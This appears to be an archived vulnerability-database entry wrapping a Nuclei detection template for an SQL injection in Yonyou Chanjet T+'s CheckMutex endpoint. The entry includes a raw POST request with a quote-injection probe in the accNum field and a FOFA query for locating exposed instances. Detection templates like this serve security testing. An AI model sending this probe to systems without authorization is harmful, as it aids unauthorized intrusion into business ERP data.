---
title: 'chanjet-tplus-checkmutex-sqli: Chanjet Tplus CheckMutex - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: Chanjet Tplus CheckMutex
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-tplus-checkmutex-sqli.yaml
biupoc_url: https://poc.biu.life/ti/gXIDbDGfXgIeGlxFhbv-vxFJhqR2ON7ByI7C1SU3fTxjqJ96i22Ei7jIZkAmSRfCRtzQ0z8fE8V5zQftDXPUTTNwBDAZpyMvjpobBLXb7dLdVZg
references:
- https://www.sentinelone.com/vulnerability-database/cve-2025-14190/
- https://dev.to/sharon_42e16b8da44dabde6d/critical-sql-injection-in-chanjet-t-erp-could-lead-to-rce-5c34
- https://s4e.io/tools/chanjet-tplus-sql-injection
- https://www.cnblogs.com/pursue-security/p/17684691.html
- https://www.secrss.com/articles/55577
- https://cn-sec.com/archives/2108255.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-tplus-checkmutex-sqli.yaml
- https://vuldb.com/?submit.699144
- https://cn-sec.com/archives/2578791.html
- https://www.sentinelone.com/vulnerability-database/cve-2024-5653/
---

# chanjet-tplus-checkmutex-sqli: Chanjet Tplus CheckMutex - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gXIDbDGfXgIeGlxFhbv-vxFJhqR2ON7ByI7C1SU3fTxjqJ96i22Ei7jIZkAmSRfCRtzQ0z8fE8V5zQftDXPUTTNwBDAZpyMvjpobBLXb7dLdVZg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Chanjet Tplus CheckMutex
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an SQL injection vulnerability in the Changjetcrm financial crm system under Yonyou.

## PoC

```yaml
id: chanjet-tplus-checkmutex-sqli

info:
  name: Chanjet Tplus CheckMutex - SQL Injection
  author: unknown
  severity: high
  description: |
    There is an SQL injection vulnerability in the Changjetcrm financial crm system under Yonyou.
  reference:
    - https://github.com/MrWQ/vulnerability-paper/blob/7551f7584bd35039028b1d9473a00201ed18e6b2/bugs/%E3%80%90%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E3%80%91%E7%94%A8%E5%8F%8B%E7%95%85%E6%8D%B7%E9%80%9A%20T%2B%20SQL%20%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="畅捷通-TPlus"
  tags: chanjet,tplus,sqli,vuln

http:
  - raw:
      - |
        POST /tplus/ajaxpro/Ufida.T.SM.UIP.MultiCompanyController,Ufida.T.SM.UIP.ashx?method=CheckMutex HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/plain
        Cookie: ASP.NET_SessionId=; sid=admin

        {"accNum": "6'", "functionTag": "SYS0104", "url": ""}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'order by begintime'
          - '"value":'
        condition: and

      - type: word
        part: header
        words:
          - "text/plain"

      - type: status
        status:
          - 200
# digest: 4a0a004730450220020eefe8132e605c32a0ba0b765a2c6a57550fdd20223464e37f2df4f85dd2fb022100974c825d2a18383da0e82a097697ecf53427b635f7f08512443f47a4e4e6006d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chanjet-tplus-checkmutex-sqli-chanjet-tplus-checkmutex-sql-injection.yaml`](../../pocs/2025/2025_chanjet-tplus-checkmutex-sqli-chanjet-tplus-checkmutex-sql-injection.yaml)


## 参考链接

- https://www.sentinelone.com/vulnerability-database/cve-2025-14190/
- https://dev.to/sharon_42e16b8da44dabde6d/critical-sql-injection-in-chanjet-t-erp-could-lead-to-rce-5c34
- https://s4e.io/tools/chanjet-tplus-sql-injection
- https://www.cnblogs.com/pursue-security/p/17684691.html
- https://www.secrss.com/articles/55577
- https://cn-sec.com/archives/2108255.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-tplus-checkmutex-sqli.yaml
- https://vuldb.com/?submit.699144
- https://cn-sec.com/archives/2578791.html
- https://www.sentinelone.com/vulnerability-database/cve-2024-5653/
